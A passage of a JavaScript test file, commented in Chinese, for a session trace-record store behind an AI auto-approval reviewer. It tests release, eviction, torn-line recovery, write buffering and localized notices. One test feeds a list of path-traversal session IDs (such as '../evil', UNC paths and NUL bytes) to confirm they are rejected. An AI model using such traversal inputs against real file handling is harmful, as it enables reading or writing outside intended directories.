  assert.equal(store.release('s1'), true, '写入静止且无未持久化行：立即释放');
  assert.equal(store.stats().sessions, 0, '会话结束的登记项已释放');
  const listed = await store.list('s1');
  assert.equal(listed.status, 'ok');
  assert.equal(listed.records.length, 1);
  assert.equal(listed.records[0].approvalId, 'a1');
  assert.equal(listed.records[0].unpersisted, false);
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.status, 'ok');
  assert.equal(detail.record.finalOutcome, 'allowed-once');
  assert.equal(detail.record.modelOutcome, 'allow', '审查行与结算行仍合并可读');
  assert.equal(store.release('s1'), true, '再次释放幂等');
  assert.equal(store.release('never-seen'), true, '没有登记项视为已释放');
});

test('ISS-593：写入在途时 release 登记待释放，写链排空后完成；有未持久化行时不释放', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  let unblock;
  const gate = new Promise((resolve) => { unblock = resolve; });
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, redact: async (text) => { await gate; return text; } });
  const write = store.record(entry({ approvalId: 'a1', callId: 'c1' }));
  await ticks();
  assert.equal(store.stats().sessions, 1);
  assert.equal(store.release('s1'), false, '写入仍在途：登记待释放');
  assert.equal(store.stats().sessions, 1, '登记待释放期间内存视图仍可用于收尾写入');
  unblock();
  assert.equal(await write, true);
  await ticks(50);
  assert.equal(store.stats().sessions, 0, '写链排空后完成释放');
  assert.equal((await store.detail('s1', 'a1')).record.persisted, true);

  // 有未持久化行：release 只登记，不能清掉唯一副本；后续写入仍失败时继续保留。
  const failingFs = memStoreFs(clock.now);
  failingFs.setAppendError(Object.assign(new Error('disk full'), { code: 'ENOSPC' }));
  const failing = createTraceStore({ dir: 'mem2', fs: failingFs, now: clock.now });
  assert.equal(await failing.record(entry({ approvalId: 'f1', callId: 'f1' })), false);
  assert.equal(failing.release('s1'), false, '有未持久化行：登记待释放但不立即清除');
  assert.equal(failing.stats().sessions, 1);
  assert.equal(failing.hasUnpersisted('s1'), true);
  assert.equal((await failing.detail('s1', 'f1')).record.persisted, false, '未持久化行仍在内存可读');
  assert.equal(await failing.record(entry({ approvalId: 'f2', callId: 'f2' })), false);
  assert.equal(failing.stats().sessions, 1, '写链排空后仍不释放未持久化缓冲');
  assert.equal(failing.hasUnpersisted('s1'), true);
});

test('ISS-593：会话结束后登记项回收、超量按最久未触碰淘汰、久未触碰回收；被淘汰的会话从磁盘完整重放', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const live = new Set();
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, maxResidentSessions: 4, idleEvictMs: 60_000, isSessionLive: (id) => live.has(id) });
  await store.init();
  for (let index = 0; index < 30; index += 1) await store.record(entry({ sessionId: `s${index}`, approvalId: `a${index}`, callId: `c${index}` }));
  // 30 个会话都已结束：写链落定即回收，一个都不留。
  assert.equal(store.stats().sessions, 0, '会话结束后登记项回收');
  assert.equal(fs.files.size, 31, '默认 0/0 不清磁盘：30 个记录文件加写者标记都在');
  const reread = await store.list('s0');
  assert.equal(reread.records.length, 1, '被淘汰的会话从磁盘完整重放');
  assert.equal(reread.records[0].approvalId, 'a0');
  // 存活会话：超量时按最久未触碰淘汰，最近触碰的留下。
  for (const name of ['v0', 'v1', 'v2', 'v3', 'v4', 'v5']) {
    live.add(name);
    await store.record(entry({ sessionId: name, approvalId: name, callId: name }));
  }
  assert.equal(store.stats().sessions, 4, '驻留登记项不超过上限');
  assert.equal(store.hasUnpersisted('v5'), false);
  assert.equal((await store.list('v5')).records[0].approvalId, 'v5');
  // 久未触碰：推进超过空闲阈值后一次读取触发回收，刚读的会话保留。
  clock.advance(120_000);
  await store.list('v5');
  assert.equal(store.stats().sessions, 1, '久未触碰的登记项回收');
  // 未持久化行所在登记项不回收。
  fs.setAppendError(Object.assign(new Error('disk full'), { code: 'ENOSPC' }));
  assert.equal(await store.record(entry({ sessionId: 'v-fail', approvalId: 'f1', callId: 'f1' })), false);
  clock.advance(120_000);
  await store.list('v5');
  assert.equal(store.hasUnpersisted('v-fail'), true, '带未持久化行的登记项不被回收');
  assert.equal(store.stats().sessions, 2);
});

// ── 自旧 lib/trace-store.js 迁入、仍保护用户结果的反例（ISS-526；ISS-536 回归）────────

test('ISS-536：clipText 字节边界工具仍保留；详情不再按旧 maxBytes 上限裁剪，磁盘不变', async (t) => {
  for (const maxBytes of [1, 2, 3, 4, 5]) {
    const clipped = clipText('长文本内容', maxBytes);
    assert.ok(clipped.length > 0, `上限 ${maxBytes} 应保留截断提示`);
    assert.ok(Buffer.byteLength(clipped, 'utf8') <= maxBytes, `上限 ${maxBytes} 的实际字节 ${Buffer.byteLength(clipped, 'utf8')} 不得超出`);
  }
  assert.equal(clipText('长文本内容', 0), '长文本内容', '0 表示不裁剪');
  assert.equal(clipText('长文本内容', 3), '…');
  assert.equal(clipText(123, 3), 123, '非字符串原样返回');
  // 右侧字节规则：切点落在完整字符结束处不误退；落在多字节字符内部退到整字符；不产替换字符。
  // 每例的输入都超过预算，期望结果连同省略号恰在预算内。
  const cases = [
    ['中文', 5, '…', '放不下首个 3 字节字符：只剩省略号'],
    ['a中文x', 7, 'a中…', '切点右侧是下一字符首字节＝完整边界，不因前面有多字节字符误退'],
    ['😀xyzw', 7, '😀…', '4 字节字符完整边界保留'],
    ['😀😀', 6, '…', '4 字节字符内部退空'],
    ['ab中c', 5, 'ab…', '切点右侧是续字节：退到前一完整字符'],
    ['aébc', 4, 'a…', '2 字节字符与 ASCII 混排：逐字节判定无特例'],
    ['éabcd', 5, 'é…', '2 字节字符完整边界保留'],
  ];
  for (const [text, maxBytes, expected, why] of cases) {
    const clipped = clipText(text, maxBytes);
    assert.equal(clipped, expected, why);
    assert.ok(Buffer.byteLength(clipped, 'utf8') <= maxBytes, `${JSON.stringify(text)} 上限 ${maxBytes} 不超预算`);
    assert.equal(clipped.includes('\uFFFD'), false, `${JSON.stringify(text)} 不产替换字符`);
  }
  // 预算与字节数：结果不超预算；恰在文本末（预算等于全文）不置截断、原文原样。
  const near = clipText('é'.repeat(4097), 8192);
  assert.ok(Buffer.byteLength(near, 'utf8') <= 8192, '修正前 8193（把首字节并入）');
  assert.ok(near.endsWith('…') && !near.includes('\uFFFD'));
  assert.equal(clipText('é'.repeat(4096), 8192), 'é'.repeat(4096), '预算恰等全文：原文原样、不置截断');
  assert.equal(clipText('中文', 4096), '中文', '预算未超：原文原样');
  // 旧 maxBytes 不再裁剪详情（只影响显示的时代已结束）；完整文本原样返回，不改磁盘。
  const dir = makeDir(t);
  const store = createTraceStore({ dir, maxBytes: 8 });
  assert.equal(await store.record(entry({ rationale: '中文理由很长很长' })), true);
  await store.flush();
  const shown = (await store.detail('s1', 'a1')).record.rationale;
  assert.equal(shown, '中文理由很长很长', '详情字段返回完整内容，不按旧字节上限裁剪');
  assert.ok(readFileSync(join(dir, 's1.jsonl'), 'utf8').includes('中文理由很长很长'), '磁盘内容保持完整');
});

test('会话键根内约束：穿越与越根形态在写入与读取两个方向都被拒；session- 前缀归一到同一文件', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  const evil = ['../evil', '..\\evil', 'a/../b', 'sub/x', '/abs', 'C:\\x', 'C:x', '\\\\srv\\share\\x', 'x:y', '.', '..', 'nul\u0000', 'session-../escape', ' session-..\\escape ', '', '   '];
  for (const id of evil) {
    assert.equal(await store.record(entry({ sessionId: id })), false, `record 拒绝 ${JSON.stringify(id)}`);
    const listed = await store.list(id);
    assert.equal(listed.status, 'failed', `list 不按无数据 ${JSON.stringify(id)}`);
    assert.equal(listed.reason, 'invalid-session-id');
    assert.deepEqual(listed.records, []);
    const detail = await store.detail(id, 'a1');
    assert.equal(detail.status, 'failed', `detail 拒绝 ${JSON.stringify(id)}`);
    assert.equal(detail.record, null);
    assert.equal(store.hasUnpersisted(id), false);
    assert.equal(store.release(id), false, 'release 不为非法键创建登记');
  }
  await store.flush();
  assert.deepEqual(readdirSync(dir).filter((name) => name.endsWith('.jsonl')), [], '根内外都没有产生任何记录文件');
  assert.equal(store.stats().sessions, 0, '非法键不创建会话登记');
  // 正常键：session- 前缀归一；文件落在配置根内。
  const uuid = '0e2f6a1e-1111-4222-8333-444455556666';
  assert.equal(await store.record(entry({ sessionId: `session-${uuid}` })), true, '正常键可写');
  await store.flush();
  assert.equal((await store.list(uuid)).records.length, 1, '带前缀与不带前缀归一到同一文件');
  assert.equal((await store.list(`session-${uuid}`)).records.length, 1);
  assert.ok(existsSync(join(dir, `${uuid}.jsonl`)), '文件落在配置根内');
});

test('末行撕裂：只丢末行并标 partial，降级事件不携带行文；追加前补分隔，新记录不粘进残行且重启可回读', async (t) => {
  const dir = makeDir(t);
  // 残迹是写方被打断前已序列化的记录前缀：同时含敏感标记、字段名、值前缀与多字节字符。前面留一个空行。
  const marker = 'SYNTH_TORN_SECRET_7f3a9c';
  const residue = `{"reviewId":"s9:c1:2","reason":"${marker}","subject":"bearer-token-密钥-${marker}`;
  writeFileSync(
    join(dir, 's9.jsonl'),
    `${JSON.stringify({ reviewId: 's9:c1:1', schemaVersion: SCHEMA_VERSION, kind: 'review', approvalId: 'a1' })}\n\n${residue}`,
    'utf8',
  );
  assert.ok(Buffer.byteLength(residue, 'utf8') > residue.length, '前置：残迹含多字节字符（字节≠字符）');
  const events = [];
  const store = createTraceStore({ dir, onDegrade: (event) => events.push(event) });
  await store.init();
  const listed = await store.list('s9');
  assert.equal(listed.status, 'partial', '撕裂后窗口可能不完整：按部分可读呈现');
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['a1'], '末行撕裂只丢末行');
  const torn = events.filter((event) => event.degraded === 'torn-line');
  assert.equal(torn.length, 1, '降级事件恰一条 torn-line');
  assert.equal(torn[0].sessionId, 's9', '会话键照常可定位');
  assert.ok(events.some((event) => event.degraded === 'corrupt-lines'), '残迹同时按损坏行计数');
  // 整份降级事件序列化后不含残迹的任何片段：敏感标记、字段名、值前缀、残行自己的 reviewId 都不出现。
  const audited = JSON.stringify(events);
  for (const fragment of [marker, 'bearer-token', '密钥', 'reviewId', 'subject', 's9:c1:2']) {
    assert.equal(audited.includes(fragment), false, `降级事件不得携带行文片段 ${JSON.stringify(fragment)}`);
  }
  // 撕裂行不挡后续写入：追加前先补分隔，新记录不粘进残行，重放也不丢。
  assert.equal(await store.record(entry({ sessionId: 's9', approvalId: 'a2' })), true);
  await store.flush();
  assert.equal((await store.list('s9')).records.length, 2);
  const restarted = createTraceStore({ dir });
  assert.equal((await restarted.list('s9')).records.length, 2, '重启（新实例）回读两条完整记录');
  assert.equal((await restarted.detail('s9', 'a2')).record.approvalId, 'a2');
  const diskLines = readFileSync(join(dir, 's9.jsonl'), 'utf8').split('\n').filter((line) => line.length > 0);
  assert.equal(diskLines.filter((line) => { try { JSON.parse(line); return true; } catch { return false; } }).length, 2, '磁盘上恰两条可解析行，残迹原样留在原处');
  assert.ok(diskLines.includes(residue), '残迹不被覆盖或改写');
});

test('并发 20 条写：串行队列不丢行、每行可解析、顺序即调用顺序；同键重复不追加；reviewIdOf 四段规则', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  const results = await Promise.all(Array.from({ length: 20 }, (_, index) => store.record(entry({ approvalId: `a${index + 1}`, callId: `c${index + 1}` }))));
  assert.equal(results.filter(Boolean).length, 20);
  await store.flush();
  const lines = readFileSync(join(dir, 's1.jsonl'), 'utf8').split('\n').filter((line) => line.length > 0);
  assert.equal(lines.length, 20, '每条记录恰一行');
  const parsed = lines.map((line) => JSON.parse(line));
  assert.deepEqual(parsed.map((row) => row.reviewId), Array.from({ length: 20 }, (_, index) => `s1:c${index + 1}:review:a${index + 1}`), '落盘顺序即调用顺序');
  assert.equal((await store.list('s1')).records.length, 20);
  // 同一 reviewId+kind 不重复追加。
  assert.equal(await store.record(entry({ approvalId: 'a1', callId: 'c1' })), false, '重复行返回 false');
  await store.flush();
  assert.equal(readFileSync(join(dir, 's1.jsonl'), 'utf8').split('\n').filter((line) => line.length > 0).length, 20, '重复行不落盘');
  assert.equal(store.stats().duplicate, 1);
  assert.equal(reviewIdOf('s1', 'c1', 'review', 'a1'), 's1:c1:review:a1');
  assert.equal(reviewIdOf('s1', undefined, 'settle', 'a1'), 's1:-:settle:a1', 'callId 缺失用 -');
});

test('参数非法的 record 不落盘也不抛错；usage 计量只读、目录不可达如实报告不抛错', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  assert.equal(await store.record({}), false);
  assert.equal(await store.record({ sessionId: '   ' }), false);
  assert.equal(await store.record({ sessionId: 's1', approvalId: 'a1' }), false, '缺 kind');
  assert.equal(await store.record({ sessionId: 's1', approvalId: 'a1', kind: 'other' }), false, 'kind 不在闭集');
  assert.equal(await store.record({ sessionId: 's1', approvalId: 7, kind: 'review' }), false, 'approvalId 非字符串');
  assert.equal(await store.record(undefined), false);
  await store.flush();
  assert.deepEqual(readdirSync(dir).filter((name) => name.endsWith('.jsonl')), [], '没有产生任何记录文件');
  assert.equal(store.stats().sessions, 0, '非法参数不创建会话登记');
  const missing = createTraceStore({ dir: join(dir, 'missing') });
  const usage = await missing.usage();
  assert.equal(typeof usage.error, 'string', '目录不可达如实报告');
  assert.equal(usage.bytes, 0);
  assert.equal(usage.files, 0);
});

// ISS-606：记录从本次故障定位到设置，保留当时生效的上限（含单位）、用量、来源与缺失项，且不补造。
test('ISS-606：故障记录带真实字段、当时上限（含单位）、用量与来源；取不到时写明缺失，服务侧限制只读', async (t) => {
  // 齐全态：审查总时限 100 毫秒用完，字段、上限、用量与（不可区分的）来源都如实落盘。
  const clock = fakeClock();
  const budgetReview = (binding, ctx) => {
    ctx.onStage('reviewing');
    return new Promise((resolve, reject) => {
      ctx.signal.addEventListener('abort', () => reject(new Error('aborted by budget')), { once: true });
    });
  };
  const budget = harness({ records: true, clock, config: { reviewer: { timeoutMs: 100 } }, review: budgetReview });
  t.after(async () => { await budget.runtime.stop(); budget.cleanup(); });
  const outcomePromise = budget.request('s1', 'c-limit');
  await until(() => budget.runtime.pendingState('s1').entries.some((entry) => entry.stage === 'reviewing'), '审查开始');
  clock.advance(100);
  assert.equal(await outcomePromise, 'rejected');
  await budget.runtime.idle();
  const budgetRow = (await budget.runtime.traceRecords('s1')).records[0];
  assert.equal(budgetRow.failureCategory, 'review-timeout');
  const budgetDetail = await budget.runtime.traceRecord('s1', budgetRow.approvalId);
  assert.deepEqual(budgetDetail.record.limit, {
    category: 'review-timeout',
    field: 'reviewer.timeoutMs',
    adjustable: 'plugin',
    value: 100,
    unit: 'ms',
    source: 'unknown',
    usage: 100,
    usageUnit: 'ms',
    missing: [],
  }, '记录带字段、当时上限、用量和来源；单位随值');

  const invalid = harness({
    records: true,
    review: async () => ({ kind: 'failure', failureCode: 'reviewer-config-invalid', failureCategory: 'review-failed', reason: 'A review configuration field is invalid. (reviewer.model)' }),
  });
  t.after(async () => { await invalid.runtime.stop(); invalid.cleanup(); });
  assert.equal(await invalid.request('s1', 'c-invalid'), 'rejected');
  await invalid.runtime.idle();
  const invalidRow = (await invalid.runtime.traceRecords('s1')).records[0];
  const invalidDetail = await invalid.runtime.traceRecord('s1', invalidRow.approvalId);
  assert.equal(invalidDetail.record.failureCode, 'reviewer-config-invalid', '失败码随记录保存，供选原因句');
  assert.deepEqual(invalidDetail.record.limit, {
    category: 'review-failed',
    field: 'reviewer.model',
    adjustable: 'plugin',
    unit: null,
    source: 'unknown',
    value: null,
    usage: null,
    usageUnit: null,
    missing: ['limit', 'usage'],
  }, '字段可定位但上限与用量取不到时明确缺失，不补 0');

  // 服务侧限制：没有插件字段可调，来源为 null，记录仍如实给出可调归属。
  const service = harness({
    records: true,
    review: async () => ({ kind: 'failure', failureCode: 'window-cannot-fit', failureCategory: 'review-failed', reason: 'The model window cannot fit the material and reply needed for this review.' }),
  });
  t.after(async () => { await service.runtime.stop(); service.cleanup(); });
  assert.equal(await service.request('s1', 'c-window'), 'rejected');
  await service.runtime.idle();
  const serviceRow = (await service.runtime.traceRecords('s1')).records[0];
  const serviceDetail = await service.runtime.traceRecord('s1', serviceRow.approvalId);
  assert.equal(serviceDetail.record.limit.adjustable, 'service', '模型服务决定的限制不能在插件中修改');
  assert.equal(serviceDetail.record.limit.field, null, '没有插件字段时不编造可打开的设置');
  assert.equal(serviceDetail.record.limit.source, null);
});

// ISS-513：语言时点——用户可见通知与理由按请求进入时的 `language.ui`（需求 §5.4），与 `language.prompt` 无关。
const CJK = /[\u3400-\u9fff]/u;

test('ISS-513：请求进入后把全局语言从 zh 改成 en，本条申请的待决通知与结算通知仍用进入时的中文；之后进入的请求用英文', async (t) => {
  const clock = fakeClock();
  let releaseReview;
  const reviewGate = new Promise((resolve) => { releaseReview = resolve; });
  let reviewCalls = 0;
  // language.ui=zh、language.prompt=en：通知、记录理由与界面标签跟 ui；提示词语言独立。
  const env = harness({
    records: true,
    clock,
    config: { language: { ui: 'zh', prompt: 'en' }, fallback: 'ask', human: { timeoutMs: 1000 } },
    review: async (binding, ctx) => {
      reviewCalls += 1;
      ctx.onStage('reviewing');
      if (reviewCalls === 1) {
        // 申请期间改全局界面语言：配置门每次读取现算，此后进入的请求按 en；本条申请已持有进入时的 zh 快照。
        env.configInput.language.ui = 'en';
        await reviewGate;
        return { kind: 'timeout' };
      }
      return { kind: 'model-allow' };
    },
  });
  t.after(async () => { await env.runtime.stop(); env.cleanup(); });
  const outcome = env.request('s1', 'c-mid-language');
  await until(() => env.runtime.pendingState('s1').entries.some((entry) => entry.stage === 'reviewing'), '审查开始');
  assert.equal(env.configInput.language.ui, 'en', '申请期间全局界面语言已改为 en');
  releaseReview();
  await until(() => env.sent.length === 1, '待决通知');
  assert.match(env.sent[0].text, /^\[自动审批\] pwsh（请求 workspace-write） 已转交人工决定。如已收到这次申请的最终结果，请以该结果为准。/u, '待决通知用进入时的中文');
  // 人工到点：结算通知仍用进入时的中文。转人工后的记录不再把系统原因写进模型理由（design §8.4
  // 「转人工前的事实」）：人工到点与转交前的审查超时都以类别码分列，记录里没有随语言变化的理由句。
  clock.advance(1000);
  assert.equal(await outcome, 'rejected');
  await env.runtime.idle();
  await until(() => env.sent.length === 2, '结算通知');
  assert.match(env.sent[1].text, /^\[自动审批\] 自动审查超时，未取得结论。/u, '结算通知用进入时的中文');
  assert.equal(env.sent[1].text.match(/等待人工作答超时，本次申请已结束。/gu)?.length, 1);
  assert.doesNotMatch(env.sent[1].text, /waiting for a human answer timed out/u, '不因实时语言换成英文');
  const row = (await env.runtime.traceRecords('s1')).records[0];
  assert.equal(row.decisionSource, 'timeout', '人工到点按超时结算，不沿用转交前的来源');
  assert.equal(row.failureCategory, 'human-timeout');
  const detail = await env.runtime.traceRecord('s1', row.approvalId);
  assert.equal(detail.record.rationale ?? undefined, undefined, '没有模型理由时不拿系统原因回填判断理由');
  assert.equal(detail.record.reviewFailure?.failureCategory, 'review-timeout', '转交前的审查超时事实分列保留');
  assert.equal(detail.record.reviewFailure?.failureStage, 'reviewing');
  assert.equal(detail.record.stage, 'waiting-human');
  // 之后进入的请求按改后的 en 结算与通知。
  assert.equal(await env.request('s1', 'c-after-language'), 'allowed-once');
  await env.runtime.idle();
  await until(() => env.sent.length === 3, '后续请求的通知');
  assert.match(env.sent[2].text, /^\[auto-approve\] Approved for this call: pwsh \(requested workspace-write\)\. You can proceed\./u, '后续请求用英文');
});

test('ISS-647：审查端口交回的材料缺口进入记录详情，记录列表不带全文', async (t) => {
  const contextGaps = {
    notes: [{ key: 'agents-file-read-failed', code: 'read-failed' }],
    readFailures: [{ kind: 'agents-file', role: 'current', reason: 'AGENTS.md: device I/O error' }],
  };
  const env = harness({
    records: true,
    review: async (binding, ctx) => {
      ctx.onStage?.('reviewing');
      return { kind: 'model-allow', risk: 'low', authorization: 'high', rationale: 'ok', contextGaps };
    },
  });
  t.after(async () => { await env.runtime.stop(); env.cleanup(); });
  assert.equal(await env.request('s1', 'c-gaps'), 'allowed-once');
  await env.runtime.idle();
  const row = (await env.runtime.traceRecords('s1')).records[0];
  assert.equal(Object.hasOwn(row, 'contextGaps'), false, '列表投影不带材料缺口');
  const detail = await env.runtime.traceRecord('s1', row.approvalId);
  assert.deepEqual(detail.record.contextGaps, contextGaps, '审查端口的材料缺口进入详情');
});

test('ISS-513：英文记录的 settle 行理由是纯英文——端口自产的超时原因按请求语言取词，不再把中文 detail 混进英文外框；通知与审计行同语', async (t) => {
  const clock = fakeClock();
  const budget = harness({
    records: true,
    clock,
    config: { language: { ui: 'en', prompt: 'en' }, reviewer: { timeoutMs: 100 } },
    review: (binding, ctx) => {
      ctx.onStage('reviewing');
      return new Promise((resolve, reject) => {
        ctx.signal.addEventListener('abort', () => reject(new Error('aborted by budget')), { once: true });
      });
    },
  });
  t.after(async () => { await budget.runtime.stop(); budget.cleanup(); });
  const outcome = budget.request('s1', 'c-en-record');
  await until(() => budget.runtime.pendingState('s1').entries.some((entry) => entry.stage === 'reviewing'), '审查开始');
  clock.advance(100);
  assert.equal(await outcome, 'rejected');
  await budget.runtime.idle();
  const row = (await budget.runtime.traceRecords('s1')).records[0];
  assert.equal(row.failureCategory, 'review-timeout');
  const detail = await budget.runtime.traceRecord('s1', row.approvalId);
  const rationale = String(detail.record.rationale);
  assert.equal(rationale, 'Automatic review timed out (Model review timed out: the total review time ran out); rejected.', '记录理由为英文定稿句');
  assert.doesNotMatch(rationale, CJK, '英文记录不含中文原因串');
  assert.match(budget.sent[0].text, /^\[auto-approve\] Model review timed out\. This request has ended\./u, '通知为英文');
  assert.doesNotMatch(budget.sent[0].text, CJK, '英文通知不含中文');
  const decide = budget.auditLines.find((line) => line.includes('phase=decide'));
  assert.match(decide, /reason="Automatic review timed out \(Model review timed out: the total review time ran out\); rejected\."/u, '审计 decide 行同语');
  assert.doesNotMatch(decide, CJK, '英文审计行不含中文原因串');
});

// ── design §8.5 第 1–5 条：普通记录写入、故障暂存与恢复（§13.3「普通记录长期写失败或首笔未决」）────
//
// 以下用例把暂存上界按比例缩小（bufferLimits），用同一套机制核对到限行为；进程级登记表在每条用例前重置，
// 避免其他用例仍在缓冲的行计入本用例的合计。上界以宿主进程为单位，跨实例合计的核对也在同一进程内完成。

const settleRow = (overrides = {}) => entry({ kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model', endedAt: 2000, ...overrides });

test('§8.5 暂存上界按进程合计：同目录新旧实例的行共用同一份额度，旧实例未写出的行占着总量', async (t) => {
  resetRecordBuffer();
  const fs = memStoreFs();
  // 可释放的卡住：追加挂在闸门上直到测试放行，之后按原序真正写入。
  let gate = Promise.resolve();
  let open = true;
  const append = fs.appendFile.bind(fs);
  fs.appendFile = async (path, data) => {
    if (!open) await gate;
    return append(path, data);
  };
  let release = () => {};
  const block = () => { open = false; gate = new Promise((resolve) => { release = resolve; }); };
  t.after(() => release());
  const limits = { rows: 6, bytes: 64 * 1024, reservedRows: 2, reservedBytes: 16 * 1024 };
  block();
  const oldStore = createTraceStore({ dir: 'mem-shared', fs, bufferLimits: limits });
  await oldStore.init();
  // 旧实例：追加挂起，之后每行都进暂存排队。
  const oldFirst = oldStore.record(entry({ approvalId: 'old-a1', callId: 'old-a1' }));
  const oldSecond = oldStore.record(entry({ approvalId: 'old-a2', callId: 'old-a2' }));
  await ticks();
  // 新实例在同一进程、同一目录接续：它的行与旧实例的行合计不得越过总量。
  const newStore = createTraceStore({ dir: 'mem-shared', fs, bufferLimits: limits });
  const newFirst = newStore.record(entry({ sessionId: 's2', approvalId: 'new-a1', callId: 'new-a1' }));
  const newSecond = newStore.record(settleRow({ sessionId: 's2', approvalId: 'new-a2', callId: 'new-a2' }));
  await ticks();
  const state = newStore.bufferState();
  assert.equal(state.maxRows, 6);
  assert.equal(state.maxBytes, 64 * 1024);
  assert.equal(state.rows, 4, '两实例的暂存行在同一进程合计里计 4 行');
  assert.ok(state.rows <= state.maxRows, '合计不越过行数上界');
  // 放行后各文件按原序落盘，暂存释放。
  open = true;
  release();
  assert.equal(await oldFirst, true);
  assert.equal(await oldSecond, true);
  assert.equal(await newFirst, true);
  assert.equal(await newSecond, true);
  assert.deepEqual(fs.files.get('mem-shared/s1.jsonl').content.trim().split('\n').map((line) => JSON.parse(line).approvalId), ['old-a1', 'old-a2']);
  assert.deepEqual(fs.files.get('mem-shared/s2.jsonl').content.trim().split('\n').map((line) => JSON.parse(line).approvalId), ['new-a1', 'new-a2']);
  assert.equal(newStore.bufferState().rows, 0, '写出成功即释放暂存');
});

test('§8.5 永久写卡住：非结算行到限先淘汰最早的未写阶段行，结算基础行用保留容量，阶段行淘汰完才动基础行', async (t) => {
  resetRecordBuffer();
  const events = [];
  const fs = memStoreFs();
  // 追加挂在闸门上直到用例结束：按文件写队列是进程级共享的，不释放会让同路径的后续用例永远排队。
  let release = () => {};
  const gate = new Promise((resolve) => { release = resolve; });
  t.after(() => release());
  fs.appendFile = async () => gate;
  // 行数上界 6，其中 2 行只留给结算行：非结算行最多 4 行，结算行可用全部 6 行。
  const limits = { rows: 6, bytes: 64 * 1024, reservedRows: 2, reservedBytes: 16 * 1024 };
  const store = createTraceStore({ dir: 'mem-stuck', fs, bufferLimits: limits, onDegrade: (event) => events.push(event) });
  await store.init();
  // 4 条 review 行恰好填满非结算容量：第 1 条是队首（卡住，不可抢占），之后 3 条进暂存。
  for (let index = 1; index <= 4; index += 1) void store.record(entry({ approvalId: `a${index}`, callId: `c${index}` }));
  await ticks();
  let state = store.bufferState();
  assert.equal(state.rows, 4, '非结算行填满 4 行');
  assert.equal(state.dropped.stage, 0);
  // 第 5 条 review 行：非结算容量已满，先淘汰最早的未写阶段行（a2），队首 a1 不可抢占。
  void store.record(entry({ approvalId: 'a5', callId: 'c5' }));
  await ticks();
  state = store.bufferState();
  assert.equal(state.rows, 4, '淘汰一行后才放行，合计仍为 4');
  assert.equal(state.dropped.stage, 1, '最早的未写阶段行被淘汰');
  assert.ok(events.some((event) => event.degraded === 'record-dropped' && event.reason === 'stage-row-evicted' && event.reviewId === reviewIdOf('s1', 'c2', 'review', 'a2')));
  const droppedDetail = await store.detail('s1', 'a2');
  assert.equal(droppedDetail.status, 'partial', '容量确认丢弃的行不报 not-found，不能当成从未记录');
  assert.equal(droppedDetail.degraded, 'record-dropped');
  assert.equal(droppedDetail.record, null);
  assert.deepEqual(droppedDetail.missing, ['review'], '详情说明缺的是这条审批的评审行');
  // 结算行不含正文：用保留容量进入，不淘汰其他行。
  void store.record(settleRow({ approvalId: 'a6', callId: 'c6' }));
  void store.record(settleRow({ approvalId: 'a7', callId: 'c7' }));
  await ticks();
  state = store.bufferState();
  assert.equal(state.rows, 6, '两条结算行进入保留容量：合计 6 = 非结算 4 + 保留 2');
  assert.equal(state.dropped.stage, 1, '结算行没有淘汰别的行');
  // 第 3 条结算行：总量已满，先淘汰最早的未写阶段行（a3）再放行。
  void store.record(settleRow({ approvalId: 'a8', callId: 'c8' }));
  await ticks();
  state = store.bufferState();
  assert.equal(state.rows, 6);
  assert.equal(state.dropped.stage, 2, '总量满时仍先淘汰阶段行');
  // 再淘汰 a4 后只剩 a5 一条未写阶段行；继续来结算行时仍先淘汰它，阶段行淘汰完才淘汰最早的未写基础行。
  void store.record(settleRow({ approvalId: 'a9', callId: 'c9' }));
  await ticks();
  state = store.bufferState();
  assert.equal(state.dropped.stage, 3, 'a4 作为最早的未写阶段行被淘汰');
  void store.record(settleRow({ approvalId: 'a10', callId: 'c10' }));
  await ticks();
  state = store.bufferState();
  assert.equal(state.dropped.stage, 4, 'a5 作为最后的未写阶段行先于基础行被淘汰');
  assert.equal(state.dropped.base, 0, '阶段行还有可淘汰的时不淘汰基础行');
  assert.equal(state.rows, 6);
  void store.record(settleRow({ approvalId: 'a11', callId: 'c11' }));
  await ticks();
  state = store.bufferState();
  assert.equal(state.dropped.base, 1, '阶段行淘汰完后淘汰最早的未写基础行（a6）');
  assert.equal(state.dropped.stage, 4, '淘汰基础行时不再动阶段计数');
  assert.equal(state.rows, 6);
  const lostBase = state.lost.find((item) => item.reviewId === reviewIdOf('s1', 'c6', 'settle', 'a6'));
  assert.ok(lostBase !== undefined, '淘汰的基础行进入受影响项');
  assert.deepEqual(lostBase.missing, ['row']);
  assert.ok(!('rationale' in lostBase) && !('prompt' in lostBase), '受影响项不含正文');
  // 队首行始终保留、不被抢占；暂存中的行仍可读，不显示为空。
  assert.equal((await store.detail('s1', 'a1')).record.persisted, false, '队首行始终保留');
  const listed = await store.list('s1');
  assert.equal(listed.hasUnpersisted, true);
  assert.equal(listed.records.length, 6);
  assert.equal(listed.status, 'partial', '列表不能把容量丢弃的行当成从未记录');
  assert.equal(listed.readState, 'partial', '列表行缺最终结果时按无法确认而不是已确认未记录');
  assert.equal(listed.degraded, 'record-dropped');
  const paged = await store.listPage('s1', { pageSize: 3 });
  assert.equal(paged.status, 'partial');
  assert.equal(paged.readState, 'partial');
  assert.equal(paged.degraded, 'record-dropped');
  assert.equal(paged.records.some((row) => row.approvalId === 'a2'), false);
  assert.equal(
    listed.records.some((row) => row.approvalId === 'a2'),
    false,
    '被淘汰审批不伪造行，只标记录不完整',
  );
});

test('§8.5 容量丢弃的行不落盘；列表/详情标 partial 且读取有界；重启后磁盘与列表一致', async (t) => {
  resetRecordBuffer();
  const fs = memStoreFs();
  let release = () => {};
  const gate = new Promise((resolve) => { release = resolve; });
  t.after(() => release());
  const append = fs.appendFile.bind(fs);
  let held = true;
  fs.appendFile = async (path, data) => {
    if (held) await gate;
    return append(path, data);
  };
  // 行数上界 3，其中 1 行只留给结算行：非结算容量 2 行；第 3 条 review 行会淘汰已排队但尚未开始写的 a2。
  const limits = { rows: 3, bytes: 64 * 1024, reservedRows: 1, reservedBytes: 16 * 1024 };
